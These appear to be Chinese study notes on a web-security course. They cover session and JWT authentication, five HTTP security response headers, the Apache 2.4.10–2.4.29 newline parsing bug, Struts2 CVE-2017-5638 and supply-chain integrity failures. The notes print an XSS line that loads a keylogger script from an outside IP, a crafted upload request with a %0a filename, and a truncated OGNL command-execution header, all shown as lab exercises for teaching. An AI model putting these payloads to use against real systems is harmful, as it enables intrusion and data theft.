| 类型 | 含义 | 实例 |
| --- | --- | --- |
| **登录过程的认证** | 首次进入时验证"你是谁" | 谜团（mituan.zone）登录页面：输入**用户名、密码以及验证码**才能通过身份认证 |
| **保持登录的认证** | 之后一段时间内不必再输账号密码 | 登录成功后浏览器中**多了一些 cookie 信息**；这些 cookie **有一定的有效期**，在有效期内 cookie 一直存在，使得下次访问该页面时**无需再次输入账号密码**，而是**直接用 cookie 信息实现身份认证** |

**导入问题的答案**：原文"自动登录"现象就是通过**保持登录的认证**实现的，而这种认证方式主要**通过会话管理来实现**。

#### 会话管理（p367-p368）

**为什么需要会话管理**：**HTTP 协议是无状态无连接的协议**——服务端对于客户端每次发送的请求**都认为它是一个新的请求**，上一次会话和下一次会话**没有联系**；因为它**无法保存登录状态**，所以从协议本身来说**不适合用来做会话管理**。

**解法**：使用一个**上层应用**去实现会话管理功能。这个应用可以**在切换页面时保持登录状态**，并且**对用户是透明的**，这样我们短时间内再次访问一个登录过的页面就会保持登录状态。

#### 基于 session 的认证（p368-p369）

**流程（4 步）**：

| 步骤 | 内容 |
| --- | --- |
| 1 | 用户首次访问 Web 应用，将账号密码通过 **POST 方式**上传 |
| 2 | Web 应用服务器检查账号密码；检查通过就给用户**配置一个 `sessionid`**，并将它**存储在服务器内存中**，之后把这个 `sessionid` 发送给用户 |
| 3 | 用户收到回应后，**再次发起请求时 cookie 中会自动包含 `sessionid` 信息** |
| 4 | 服务器检查其中的 `sessionid`，**获取用户的登录信息**；信息正确 → 保持登录成功状态；否则需要重新进行登录过程的认证 |

**`sessionid` 的存放位置与安全性（必背）**：`sessionid` 的位置可能在 **URL、隐藏域以及 cookie** 中。**由于 cookie 信息较为隐蔽些，所以将 `sessionid` 放在 cookie 中相对来说更为安全**，因此这一实现方式**也最普遍**。

**过期时间（重要防御）**：为了安全考虑，Web 应用通常会给 `sessionid` **设置一个过期时间**，使得 `sessionid` **仅在某个时间段内有效**，这样可以**有效地抵御攻击者盗用 `sessionid` 绕过身份认证**的行为。

> [!info] 建议复习原书图表：第 368 页 - 图「基于 session 的认证实现方式」
> 核心结论：session 方案的"状态"保存在**服务端内存**，`sessionid` 只是一个**索引**；因此服务端可以主动失效它（这是相比 Token 的一大优势）。

##### 典型攻击：会话固定攻击（p369）

**触发条件**：`sessionid` 可以存在于 **URL** 中；**在这种情况下，如果登录前后 `sessionid` 不变化**，攻击者就可以发起会话固定攻击。

**攻击步骤**：

| 步骤 | 内容 |
| --- | --- |
| 1 | 攻击者首先访问一个需要登录的网站，**获取到 Web 应用返回的 `sessionid` 信息** |
| 2 | 由于攻击者没有账户密码，只能**发送一个诱骗信息给受害者**，使得**受害者用这个 `sessionid` 实现登录操作** |
| 3 | 这样攻击者的 `sessionid` 就**通过了验证** |
| 4 | 攻击者再次用这个 `sessionid` 信息访问被攻击网站时，可以**直接通过保持登录的认证** |

**结论**：这就是**将 `sessionid` 信息放在 URL 中的安全隐患**。

**修复方案**：**登录后必须重新生成 `sessionid`**（session rotation），使登录前后的 `sessionid` 不同；同时不要把 `sessionid` 放在 URL 中（会随 Referer、日志、浏览器历史泄露）。

> [!question] 两位读者的共同质疑（原文未答，值得记录）
> - **clay**（2022-03-03）："在基于 session 的认证一节的攻击案例中，**为什么攻击者没有登录的情况下服务器就会返回一个 sessionid**？而且这个 sessionid 还是需要用户登录后才可以通过验证？**现实业务真的有这种设计逻辑吗？**"
> - **peter**（2022-03-03）Q4：会话固定攻击图中第一步 login，网站为什么返回 sessionid？既然攻击者没有用户名和密码，他也没法 login 啊。login 失败，网站怎么会返回 sessionid？
> → **原文均未附作者答复**。补充理解：这正是会话固定成立的前提——**应用在用户认证前就预分配了 sessionid（匿名会话），且认证成功后没有轮换它**。现实中确实存在这类设计缺陷，也正是 CWE-384（Session Fixation）的成因。

#### 基于 Token 的认证（p370-p371）

**流程**：

| 步骤 | 内容 |
| --- | --- |
| 1 | 用户通过 **POST 方式上传账号密码**信息，进行登录过程的认证 |
| 2 | Web 应用服务器检查账号密码；正确则**生成一个包含密码信息的 Token 值**（这里以 **JWT，JSON Web Token** 为例） |
| 3 | 服务器将这个 Token 信息发送给浏览器 |
| 4 | 浏览器将这个 Token 信息**保存在 Header 中**，使得**以后每次请求的 Header 中都会包含这个 Token 信息** |
| 5 | 服务器接收到 Token 后，**从中提取出用户的账户信息**并检测，然后将响应发回浏览器 |

##### JWT 的三段结构（p371，必背）

一个完整的 JWT 信息可以根据 **`.`** 分割成三个部分：

| 部分 | 内容 | 说明 |
| --- | --- | --- |
| **第一部分 Header** | `alg`、`typ` | `alg` 的内容设置的是 signature 中**签名使用的算法**；`typ` 的内容**定义了这个 Token 的类型** |
| **第二部分 Payload** | 用户相关的信息 | Web 应用可以**根据这些信息来确定用户的身份** |
| **第三部分 Signature** | 对 Token 信息的**完整性验证签名** | 其中需要用到**仅有服务器知道的 `secret` 信息**，这也是导致**攻击者无法伪造 Token 信息的关键** |

**JWT 的安全风险（必背）**：**Header 以及 Payload 用到的都是些通用数据，攻击者很容易就可以伪造出来**；**唯一有难度的是对 `secret` 签名部分的伪造**。事实上，攻击者可以通过**密钥爆破**的方式，尝试进行 Signature 信息的伪造。**一旦伪造成功，攻击者就可以以任意身份登录这个 Web 应用**，这对 Web 应用来说是极大的威胁。

**防御**：**Token 信息的设计者，需要有意识地提高 `secret` 的复杂度**。

> [!info] 建议复习原书图表：第 371 页 - 图「JWT 的组成结构（三段 base64）」
> 核心结论：JWT 的前两段是**明文 base64**（不是加密），安全性**全部押在 Signature 与 `secret` 的复杂度上**；一旦 `secret` 弱或被爆破，等于拿到了任意身份签发权。

> [!tip] 关联记忆
> - 与第 06 讲"加密失败"、第 11 讲"加盐"呼应：`secret` 的复杂度问题本质是**密钥熵不足**；
> - 与第 27 讲 OAuth 呼应：OAuth 的 `access_token` 正是 Token 体系在**跨应用授权**场景下的形态；
> - 与第 22 讲呼应：XSS 盗取 cookie/token 后即可直接冒充身份。

#### 单点登录（p371-p372）

**动因**：同一个公司可能研发出多个 Web 应用，如果每个应用都需要分开登录注册，**既让用户不方便，也增加开发成本**。

**定义**：单点登录（SSO）就是**用户只需要登录一次就可以访问所有相互信任的应用系统**。

**价值**：
- 它把**认证的流程统一起来**，使得**认证的风险集中化**；
- 这样**只需要在那统一的登录流程中做好安全认证措施**，就可以实现对**多个应用**的身份验证；
- **既能降低开发成本，也可以提高登录的安全性**。

#### 总结与思考题（p372-p373）

- 身份认证方式：账号密码 / cookie(session) / Token / 数字证书 / 手机验证码；
- 两类认证：**登录过程的认证** 与 **保持登录的认证**（后者由会话管理实现）；
- 两种会话管理：**基于 session**（状态在服务端，sessionid 建议放 cookie，需设置过期时间，警惕会话固定）与 **基于 Token**（JWT 三段结构，安全性依赖 secret，警惕密钥爆破）；
- 多应用方案：**单点登录**。

> [!question] 思考题（原文）
> "你知道在基于 session 的保持登录认证中，**为什么将 session 信息放置在 cookie 中会更加安全吗？**"
> → 原文未附作者答复。可结合正文自答：因为 cookie 相对 **URL（会出现在地址栏、Referer、日志、浏览器历史）** 与 **隐藏域（会出现在页面源码、可被缓存）** 更**隐蔽**；且 cookie 可配合 `HttpOnly`（禁止 JS 读取）、`Secure`（仅 HTTPS 传输）、`SameSite`（限制跨站发送）进一步加固（见第 30 讲 Set-Cookie 部分）。
> → 精选留言 **若镜O**（2022-03-08）追问："sessionid 存在 cookie 中，这个很容易 copy 走，感觉这个设计很不安全呀？为啥目前这是普遍的登录认证方式呀？" —— **原文未附作者答复**。

> [!question] 精选留言摘录（p373-p374，原文均未附作者答复）
> - **peter**（2022-03-03）Q1：session 由哪几个方面决定？（其理解：电脑 + 浏览器 + 用户账号；同一浏览器不同 tab 是同一 session，不同浏览器是不同 session）Q2：session 认证第三步的 "auth req" 是浏览器发送、用户无感知的吗？Q3：现在 cookie 还被大量使用吗？浏览器禁止 cookie 怎么办？cookie 容易被黑客破解吗？
> - **peter**（2022-03-03）Q5：Token 部分**两个 header 是什么关系**？（其理解：前一个 header 指 **HTTP 消息的请求头**；后一个 header 是 **JWT 内容的构成部分**）—— 这个理解是**正确的**，本讲正文也分别用到了这两个含义。

### 30｜HTTP Header 安全标志：协议级别的安全支持（p376）

> [!abstract] 本讲主线
> 用"人与人的沟通需要隐形协议（语言）"类比引出 HTTP 协议。HTTP 除了传输页面，还能**在协议层面提供安全支持**。本讲学习 **5 个典型 HTTP 安全响应头**：`HSTS`、`CSP`、`X-Frame-Options`、`Access-Control-Allow-Origin`、`Set-Cookie`。

#### HTTP 协议基础（p376-p378）

| 维度 | 内容 |
| --- | --- |
| 全称 | **HTTP**，即**超文本传输协议**（Hyper Text Transfer Protocol） |
| 性质 | 一个简单的**请求 - 响应协议**，**通常运行在 TCP 协议之上** |
| 作用 | 规定了**Web 客户端如何从 Web 服务器请求 Web 页面**，以及**服务器如何把 Web 页面传送给客户端**；指定了客户端可能发送给服务器什么样的消息以及得到什么样的响应 |
| 历史评价 | 这个协议是**早期 Web 成功的有功之臣**，因为它使开发和部署非常得直截了当 |

**请求报文示例（访问百度，BurpSuite 捕获，原文原样）**：

```http
GET / HTTP/1.1
Host: www.baidu.com
Cookie: BIDUPSID=D6FC148CB0142694E6019498ECE6FA8F; PSTM=1644916942; 
...
Accept-Encoding: gzip, deflate
Accept-Language: zh-CN,zh;q=0.9
Connection: close
```

- 报文中**第一行**内容为 **HTTP 请求的方式**以及所用到的 **HTTP 协议版本**；
- 其它行都是定义的 **HTTP 请求头信息（HTTP Request Header）**。

**响应报文示例（原文原样）**：

```http
HTTP/1.1 200 OK
Bdpagetype: 1
Bdqid: 0xeafae0b1000f161a
Cache-Control: private
Content-Type: text/html;charset=utf-8
Date: Tue, 15 Feb 2022 12:35:42 GMT
Expires: Tue, 15 Feb 2022 12:35:31 GMT
Server: BWS/1.1
Set-Cookie: BDSVRTM=0; path=/
Set-Cookie: BD_HOME=1; path=/
Set-Cookie: H_PS_PSSID=35410_35104_31254_34584_35491_35872_35796_35324_26350_35
Strict-Transport-Security: max-age=172800
...
<!DOCTYPE html><!--STATUS OK-->
<html>...</html>
```

- 响应报文**第一行**也是所使用的 **HTTP 协议版本信息**，后面跟上**响应的状态码**；
- 下面几行包含 **HTTP Response Header（响应头）**；
- 最后，从 **`<html>`** 标签开始是**响应页面的内容**。

> [!note] 关键论断
> HTTP Header 按功能分为**请求头**（包含有关要获取资源的**客户端信息**）与**响应头**（包含有关响应的**附加信息**）。**有关安全的 HTTP 头，都被设在 HTTP 响应标头中**——它们用于**定义是否应在 Web 浏览器上激活一些安全预防措施**。

#### ① HSTS 标志（p379-p382）

| 维度 | 内容 |
| --- | --- |
| 全称 | **HSTS** = **HTTP Strict Transport Security** |
| 地位 | Web 应用**使用最广泛**的安全标志之一 |
| 作用 | 告诉浏览器**只能通过 HTTPS 协议访问当前资源**，而**不可以使用 HTTP 访问** |

**先看 HTTP 为什么不安全的两点缺陷（必背）**：

| 缺陷 | 说明 | 后果 |
| --- | --- | --- |
| **数据的明文传送** | 最常用的攻击手法就是**网络嗅探**：攻击者试图从传输过程中分析出敏感数据，例如**从管理员对 Web 程序后台的登录过程中获取网站的账号密码**，从而获取网站管理权限 | 账号密码泄露 |
| **消息完整性检测的缺乏** | HTTP 在传输客户端请求和服务端响应时，**唯一的数据完整性检验就是在报文头部包含了本次传输数据的长度**，而对**内容是否被篡改不作确认** | 攻击者可轻易发动**中间人攻击**，修改传输数据，甚至**插入恶意代码——只需要保证传输数据长度不变即可** |

**HTTPS 的定义**：**HTTPS = HTTP + TLS/SSL 协议**，是**可进行加密传输、可检测消息完整性**的网络协议。

**实证（百度）**：

| 步骤 | 现象 |
| --- | --- |
| 1 | 先用 **HTTP** 协议访问百度 | 收到响应 **302**（需要进行跳转操作）；从 **`location`** 信息中发现它会跳转到百度的 HTTPS 服务 |
| 2 | 观察到发往 `https://www.baidu.com` 的请求报文 | 请求报文中配置了 **`Strict-Transport-Security`，赋值为 `max-age=172800`**，即有效时间 **172800 秒 = 48 小时** |
| 3 | 清空 HTTP history，再次用 **HTTP** 协议访问百度 | **HTTP 访问直接变为了更安全的 HTTPS 访问** → 这就是 HSTS 标志的作用 |

> [!tip] HSTS 解决了什么问题
> 没有 HSTS 时，用户第一次用 `http://` 访问会经历一次**明文 302 跳转**，这一跳仍可被中间人劫持（SSL Stripping）。HSTS 让浏览器在 `max-age` 内**直接把 HTTP 改写为 HTTPS**，跳过那次可被劫持的跳转。

#### ② CSP 标志（p382-p383）

**回顾**：CSP 即 **Content-Security-Policy**，在第 23 讲学习 **XSS** 防御时提到过；事实上它**也是一个 HTTP 安全响应头**，可以用来**定义页面可以加载哪些资源**。

**配置示例（原文原样）**：

```http
Content-Security-Policy: script-src 'self'
```

**含义**：值为 **`script-src 'self'`**，代表会对 **JavaScript 代码的加载做一些限制**，**仅允许加载与 Web 页面相同来源的 JavaScript 代码**。注意，**这里的"相同来源"指的是相同的协议、域名和端口**。

**防御效果（对照第 22 讲按键记录）**：回顾用 XSS 实现按键记录需要利用如下语句**加载恶意服务器上的 `keylogger.js`**：

```html
<script%20src=http://192.168.3.193/keylogger.js></script>
```

如果被攻击的 Web 应用添加了上述 CSP 策略，就会导致**该 JavaScript 代码加载失败**，从而无法实现攻击行为。

> [!warning] 原文笔误标注
> 本讲中该载荷写作 `<script%20src=...>`，其中 `%20`（空格）被放在了 `<script` 与 `src` 之间。对比第 22 讲 p272 的原文为 **`<script src=http://192.168.3.193/keylogger.js></script>`**（正常空格）。本处**按本讲原文保留**，复习时以第 22 讲写法为准。

#### ③ X-Frame-Options 标志（p383-p384）

**作用**：用来配置**是否允许一个页面可在 `<frame>`、`<iframe>`、`<embed>` 或者 `<object>` 中展现**设置的内容。

**配置示例（原文原样）**：

```http
X-Frame-Options: DENY
```

**三个取值（必背）**：

| 取值 | 含义 |
| --- | --- |
| **`DENY`** | 该页面**不允许在 frame 等上述标签中展示任何内容** |
| **`SAMEORIGIN`** | **仅允许**在上述标签中展示**与当前页面域名相同**的内容 |
| **`ALLOW-FROM uri`** | **仅允许**在其中展示 **`uri` 对应页面**的内容 |

**防御效果**：回顾第 22 讲用 **XSS** 实现的**广告植入**，如果 Web 应用在响应中配置了这一标签，**就可以有效地抵御广告的植入**（同时也抵御点击劫持 Clickjacking）。

#### ④ `Access-Control-Allow-Origin` 标志（p384-p385）

**作用**：指定**该响应的资源是否被允许与给定的 origin 共享**，可以用来进行**资源的访问权限设置**。

**两种配置方式（原文原样）**：

```http
Access-Control-Allow-Origin: *
# 或
Access-Control-Allow-Origin: https://mituan.zone
```

| 配置 | 含义 |
| --- | --- |
| **`*`** | **允许所有域名**访问当前响应的资源 |
| **一个具体的 uri** | **仅允许该域名**访问当前响应的资源 |

**结论**：`Access-Control-Allow-Origin` 标志可以使网站之间**安全地跨域获取资源**。

> [!warning] CORS 配置红线
> `Access-Control-Allow-Origin: *` 是**最常被误用**的配置。若响应中同时携带用户身份（Cookie / 凭证），绝不能设为 `*`（浏览器会拒绝）；应对 origin 做**服务端白名单校验**后**回显具体域名**。另外，当允许携带凭证时还需 `Access-Control-Allow-Credentials: true` 且 `Allow-Origin` 不能为 `*`。错误配置会直接导致**跨域读取敏感数据**（与第 01 讲 CORS 越权呼应）。

#### ⑤ `Set-Cookie` 标志（p385）

**作用**：上一讲学到的**保持登录状态的认证，事实上就是通过 `Set-Cookie` 来实现的**。`Set-Cookie` **不仅可以用来配置浏览器的 Cookie 信息，同时它还能对 Cookie 信息进行一些保护**。

**配置示例（原文原样）**：

```http
Set-Cookie: <cookie-name>=<cookie-value>; Secure; HttpOnly
```

**两个保护属性（必背）**：

| 属性 | 作用 | 防御效果 |
| --- | --- | --- |
| **`Secure`** | **强制 cookie 只能在 HTTPS 环境下传递** | 防止明文传输中被嗅探 |
| **`HttpOnly`** | **禁止使用 JavaScript 去存取 cookie** | 直接废掉第 22 讲"`<script>` + `document.cookie` 外带"这条盗取链路 |

**结论**：它们都可以**有效地保护 cookie 信息，防止攻击者窃取 cookie**。

> [!tip] 三个 Cookie 安全属性的完整记忆（本讲 + 第 05 讲）
> - **`HttpOnly`**：防 JS 读取 → 缓解 XSS 后的会话劫持（本讲）；
> - **`Secure`**：仅 HTTPS 传输 → 防嗅探（本讲）；
> - **`SameSite`**（Lax / Strict / None）：限制跨站发送 → 缓解 **CSRF**（第 05 讲留言部分）。

#### 总结与思考题（p385-p386）

- HTTP 协议除传输外，还能在**协议级别**提供安全支持；安全标志都在**响应头**中；
- 五个典型安全响应头：`HSTS`、`CSP`、`X-Frame-Options`、`Access-Control-Allow-Origin`、`Set-Cookie`。

> [!question] 思考题（原文）
> "你知道还有哪些 HTTP Header 可以对 Web 应用提供安全支持吗？" —— 原文未附答复。
> 精选留言 **peter**（2022-03-05）Q1：怎么控制浏览器的加载顺序（缓存 → CDN → 服务器）？是通过 HTTP 响应头控制吗？ —— **原文未附作者答复**。
> 补充（本笔记整理，便于复习，非原文内容）：常见还有 `X-Content-Type-Options: nosniff`（防 MIME 嗅探，第 21 讲留言 DoHer4S 亦提到）、`Referrer-Policy`、`X-XSS-Protection`、`Permissions-Policy` 等。

### 31｜易受攻击和过时的组件：DevSecOps 与依赖项安全检查（p387）

> [!abstract] 本讲主线
> 用**木桶效应**立论：Web 应用的安全强度由**所用组件中最脆弱的那一个**决定。本讲：什么是组件（三个基础组件）→ 两个典型组件漏洞（**Apache 换行解析漏洞**、**Struts2 远程代码执行 CVE-2017-5638**）→ 防御思路 → **DevOps / DevSecOps**。

#### 木桶效应 与 什么是组件（p387-p388）

**木桶效应**：假设木桶底面为一整块木板、桶身由 **15 块木板**组成，用它装尽可能多的水，**它能装水的数量仅与木板中高度最低的相关**。

**对应到 Web 安全**：假设 Web 应用运用了多个组件（例如 **Struts、Apache**），那么**它的安全强度也是由这些组件中最脆弱的一个所决定**。所以开发 Web 应用时，需要**确保每一个组件都不存在已知的安全问题**。

**三个基础组件**：

| 基础组件 | 作用 |
| --- | --- |
| **Web 应用服务组件** | 用于**运行 Web 应用** |
| **Web 数据库组件** | 用于给 Web 应用**提供需要的数据** |
| **Web 客户端浏览器组件** | 用来**展示 Web 应用返回的内容**，同时**决定用户与 Web 应用的交互方式** |

**组件的嵌套性**：上述三个基础组件本身**也是由多个组件所构成的**——例如 Web 应用服务器可能包含 **Struts、Apache** 应用等多个组件，而 Struts、Apache 内部也会包含很多组件。

> [!note] 组件的灵活定义（原文）
> "所以组件是一个很灵活的说法，你可以将它简单地理解为是一个**独立功能单元**。"

**为什么棘手**：随着 Web 应用功能越来越复杂，**应用中组件的个数也在不断提升**，我们**难以确保每个组件都是安全的**。这个问题在 **OWASP 2021 中荣获第六位**（即 A06：易受攻击和过时的组件）。

#### 典型组件漏洞一：Apache 换行解析漏洞（p389-p391）

**影响版本**：**Apache 2.4.10 - 2.4.29**（原文明确给出版本区间，是本讲必背数据之一）。

**靶场与过滤逻辑**：

1. 文件上传靶场，上传一个 `test.php` 文件，点击提交 → 页面返回 **`bad file`**；
2. 查看靶场源码，看到如下过滤代码（原文原样）：

```php
if(in_array($ext, ['php', 'php3', 'php4', 'php5', 'phtml', 'pht'])) {
       exit('bad file');
   }
```

3. 这是**基于黑名单的过滤方式**，所以无法直接上传 php 相关后缀的文件名 → 尝试利用**换行解析漏洞**。

**拦截到的上传报文（原文原样）**：

```http
POST /index.php HTTP/1.1
Host: 127.0.0.1
Content-Length: 298
Cache-Control: max-age=0
sec-ch-ua: "Chromium";v="95", ";Not A Brand";v="99"
sec-ch-ua-mobile: ?0
sec-ch-ua-platform: "macOS"
Upgrade-Insecure-Requests: 1
Origin: http://127.0.0.1
Content-Type: multipart/form-data; boundary=----WebKitFormBoundaryD5b4HReBGGEbO
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/
Sec-Fetch-Site: same-origin
Sec-Fetch-Mode: navigate
Sec-Fetch-User: ?1
Sec-Fetch-Dest: document
Referer: http://127.0.0.1/
Accept-Encoding: gzip, deflate
Accept-Language: zh-CN,zh;q=0.9
Connection: close
------WebKitFormBoundaryD5b4HReBGGEbOB2B
Content-Disposition: form-data; name="file"; filename="test.php"
Content-Type: text/php
<?php phpinfo();?>
------WebKitFormBoundaryD5b4HReBGGEbOB2B
Content-Disposition: form-data; name="name"
test.php
------WebKitFormBoundaryD5b4HReBGGEbOB2B--
```

**利用步骤（原文）**：

| 步骤 | 操作 |
| --- | --- |
| 1 | 开启 BurpSuite 拦截文件上传报文 |
| 2 | **在倒数第二行 `test.php` 的最后加上一个空格符** |
| 3 | **点击 Hex 格式**，找到刚刚输入的空格，**将它改为 `0a`** |
| 4 | 将修改后的报文发送出去 → **响应中不再提示 `bad file`** |
| 5 | 访问 **`test.php%0a`** 路径 → 上传文件成功，**成功输出了其中的 PHP 语句**；观察到 **Apache 的版本信息为 2.4.10**，确实是存在换行解析漏洞的版本 |

**漏洞原理（必背，原文结论）**：
- **`%0a` 代表换行符**；
- **Apache 是使用 `.php$` 的正则匹配方式来检测 php 后缀的文件**；
- 而 **`$` 是匹配字符串中结尾的位置**，且**如果存在换行符，则匹配换行符为结尾**；
- 所以在上述示例中，利用**换行符 `%0a` 与 `$` 匹配**，使得上传的文件 **`test.php%0a` 被当作 PHP 文件解析**。

**修复**：在开发 Web 应用时，**需要避免使用漏洞存在的版本**（2.4.10 - 2.4.29）。

> [!tip] 与第 28 讲的对照（易混点）
> - 第 28 讲 Apache 案例是 **`AddHandler` 配置错误** + 多层扩展名 `test.php.xyz.jpg`；
> - 本讲 Apache 案例是 **版本自身的 `.php$` 正则缺陷** + 文件名末尾加 `%0a`。
> 一个是**配置问题**，一个是**组件自身漏洞**，分类不同，复习时别混淆。

#### 典型组件漏洞二：Struts2 远程代码执行漏洞 CVE-2017-5638（p391-p395）

**Struts2 是什么**：一个 **Java Web 应用框架**，可以帮助我们**更容易地去构建一个 Web 应用**。

**漏洞产生的原理（原文链条，必背）**：

| 环节 | 内容 |
| --- | --- |
| 1 | Struts2 漏洞发生在**文件上传过程**中 |
| 2 | 上传和下载在 Web 应用中属于常用功能，可是 **Struts2 本身并没有提供这个功能，而是选择调用模块 `Jakarta` 来实现文件的上传** |
| 3 | **这个 `Jakarta` 在处理文件上传请求时，会对异常信息进行 `OGNL` 表达式解析处理** ← **导致漏洞产生的核心因素** |
| 4 | 攻击者用 BurpSuite 捕获报文，将 HTTP 请求头中的 **`Content-Type` 改为包含 `multipart/form-data` 的 OGNL 恶意命令** |
| 5 | Struts2 接收到请求后，由于 `Content-Type` 的值包含 `multipart/form-data`，所以**认为这是一个文件上传请求**，进而交给 `Jakarta` 处理 |
| 6 | 但 `Content-Type` 中包含**恶意的 OGNL 代码**，导致 `Jakarta` 处理时发现**异常**，并将**异常信息交给 OGNL 表达式解析处理** |
| 7 | 于是**恶意 OGNL 代码被执行** |

**影响版本**：**Struts 2.3.5 - Struts 2.3.31** 以及 **Struts 2.5 - Struts 2.5.10**。

**实战（谜团靶场）**：

1. 登录谜团（mituan.zone）并选择【**易受攻击和过时的组件 CVE-2017-5638**】靶机；
2. 刷新页面，用 BurpSuite 拦截请求，获取到如下报文（原文原样）：

```http
GET /showcase.action HTTP/1.1
Host: 127.0.0.1:8080
sec-ch-ua: "Chromium";v="95", ";Not A Brand";v="99"
sec-ch-ua-mobile: ?0
sec-ch-ua-platform: "macOS"
Upgrade-Insecure-Requests: 1
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/
Sec-Fetch-Site: none
Sec-Fetch-Mode: navigate
Sec-Fetch-User: ?1
Sec-Fetch-Dest: document
Accept-Encoding: gzip, deflate
Accept-Language: zh-CN,zh;q=0.9
Connection: close
```

3. 给它**添加一个 `Content-Type` 请求头**，并将**包含 `multipart/form-data` 字符串的恶意 payload** 作为它的值（原文原样，**已被 PDF 换行截断**）：

```http
GET /showcase.action HTTP/1.1
Host: 127.0.0.1:8080
Cache-Control: max-age=0
sec-ch-ua: "Chromium";v="95", ";Not A Brand";v="99"
sec-ch-ua-mobile: ?0
sec-ch-ua-platform: "macOS"
Upgrade-Insecure-Requests: 1
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/
Sec-Fetch-Site: none
Content-Type: 
%{(#_='multipart/form-data').(#dm=@ognl.OgnlContext@DEFAULT_MEMBER_ACCESS).(#_m
Sec-Fetch-Mode: navigate
Sec-Fetch-User: ?1
Sec-Fetch-Dest: document
Accept-Encoding: gzip, deflate
Accept-Language: zh-CN,zh;q=0.9
Cookie: JSESSIONID=C7D2C0C8353A3D952C576487D42216E3
Connection: close
```

4. payload 是一段 **OGNL 语句**；其中 **`cmd` 的值指定为 `ls -l`**，这样可以让 Web 应用执行 `ls -l` 命令并将输出返回；
5. 发送修改后的报文 → **页面响应内容变为 `ls -l` 的结果**，攻击成功。

> [!warning] 原文载荷不完整
> 上述 `Content-Type` 的 OGNL payload 在原文中**被 PDF 换行截断**（停在 `(#_m`），**原文未给出完整 payload**。本笔记不做补全，仅标注缺失。

#### 防御方式（p395）

**基本做法**：了解开发的 Web 应用中**所有的组件信息** → 对它们进行检查，**判断其中是否有不安全的组件存在** → 如果存在就对它们进行**限制或修改**，解决安全隐患 → 同时**持续关注这些组件的安全信息**。

**困难**：上述措施实施起来比较困难，**毕竟一个 Web 应用可能会用到很多的组件** → 解法是 **DevSecOps**。

#### DevOps 与 DevSecOps（p395-p396）

**DevOps（先铺垫）**：

| 维度 | 内容 |
| --- | --- |
| 全称 | **DevOps** = **有质量保证的开发与运维** |
| 性质 | 代表一组**过程、方法与系统的统称**，用于促进**开发、技术运营以及质量保障部门**之间的沟通、协作与调整 |
| 运维侧变化 | 在 DevOps 模式下，**运维人员会在项目开发期就介入到开发过程中**，了解开发人员使用的**系统架构和技术路线**，从而制定适当的运维方案 |
| 开发侧变化 | **开发人员也会在运维的初期参与到系统部署中**，并提供系统部署的优化建议 |
| 收益 | 加深开发与运维的协作，使彼此更了解应用的整体情况，有助于提高实施效率 |

**DevSecOps**：

- 相比 DevOps 多了 **Sec** 三个字母，事实上它就是**将安全性无缝集成到 DevOps 的每个阶段**；
- 它**统一了开发活动、操作支持和安全检查**；
- **在 DevSecOps 中，对代码的任何更改都会触发安全检查**，其中若存在**易受攻击和不安全的组件，就会很快被发现及更改**。

> [!tip] 一句话记忆
> **DevOps 解决"快"，DevSecOps 解决"又快又安全"** —— 把安全检查做成**流水线里的强制关卡**，而不是上线前的补作业。

#### 总结与思考题（p396-p397）

- 组件 = 独立功能单元，可以嵌套；三个基础组件是 Web 应用服务 / Web 数据库 / Web 客户端浏览器；
- Apache 换行解析漏洞（2.4.10-2.4.29，`.php$` + `%0a`）、Struts2 CVE-2017-5638（Jakarta + OGNL，2.3.5-2.3.31 / 2.5-2.5.10）；
- 抵御组件不安全：**用 DevSecOps 方式开发，对所用组件及依赖项进行及时的检测**。

> [!question] 思考题（原文）
> "你还知道哪些组件安全问题吗？以及如何防御？"
> → 精选留言 **DoHer4S**（2022-03-08）：安全组件比如比较著名的 **Apache Shiro**（关于 Apache 的 Web 安全组件，**CVE-2020-17523**）；**漏洞大户：IIS**，基本上一搜一大堆。
> → 精选留言 **leslie**（2022-03-07）：**Sec 处于 Dev 和 Ops 的全生命周期**。

### 32｜软件和数据完整性故障：SolarWinds 事件的幕后黑手（p398）

> [!abstract] 本讲主线
> 设想：你常用的应用被篡改，而**应用没有检测出代码被更改**，你正常使用时就会执行攻击者写入的恶意代码。本讲把"完整性故障"拆成两条：**软件完整性故障**（运行代码被篡改，代表案例 **SolarWinds 供应链攻击**）与**数据完整性故障**（传输数据被篡改，代表案例 **cookie 改用户名越权**），最后给三类针对性防御。
> 注：原标题在 PDF 中提取为"幕后⿊⼿"（生僻字形乱码），正确应为**幕后黑手**。

#### 软件完整性故障 vs 数据完整性故障（p398-p399）

| 类型 | 定义 | 后果 |
| --- | --- | --- |
| **软件完整性故障** | 应用的**运行代码可能受到篡改**；攻击者可以将**恶意代码加入到应用程序中**，使得应用程序运行时，恶意代码也被执行 | 设备/系统被破坏 |
| **数据完整性故障** | 应用**发送的数据可能受到篡改**；攻击者可以通过修改一些数据，实现**欺骗其他用户乃至绕过访问控制** | 越权、欺骗 |

#### 软件完整性故障的三种攻击方式（p399-p400）

| # | 方式 | 原理 | 关键条件 |
| --- | --- | --- | --- |
| 1 | **篡改不可信依赖项** | 当应用依赖于一些**来源不可信的插件或模块**时，攻击者尝试**对这些依赖项的代码进行修改** → 应用在引入依赖项时也把恶意代码引入 | 依赖来源不可信 |
| 2 | **污染 CI/CD 管道** | 当应用的 **CI/CD 管道安全性不充分**时，攻击者可以在 CI/CD 过程中**向应用代码插入恶意代码**；如果这段代码**可以绕过 CI/CD 阶段安全性的测试**，那么它将**随着应用一起被部署、使用以及执行** | CI/CD 安全不足 |
| 3 | **投毒更新包** | 应用更新时**没有对更新的内容进行完整性验证**就把它添加到应用中 → 攻击者将**自己准备的恶意更新包**进行上传，供其他用户使用更新 → 用户更新时恶意代码加入应用 | 更新过程无完整性校验 |

**CI/CD 概念（必背）**：
- **CI/CD = Continuous Integration（持续集成） + Continuous Delivery（持续交付/部署）**；
- 上一讲学习了 **DevOps 理念**，而 **CI/CD 管道实际上就是实现这种理念的具体方法**；
- 它可以使得开发和运营团队**在整个软件开发生命周期中进行协作**，完成**代码从构建到部署乃至最后的安全性检测**这些阶段。

> [!danger] 最坏情况（原文强调）
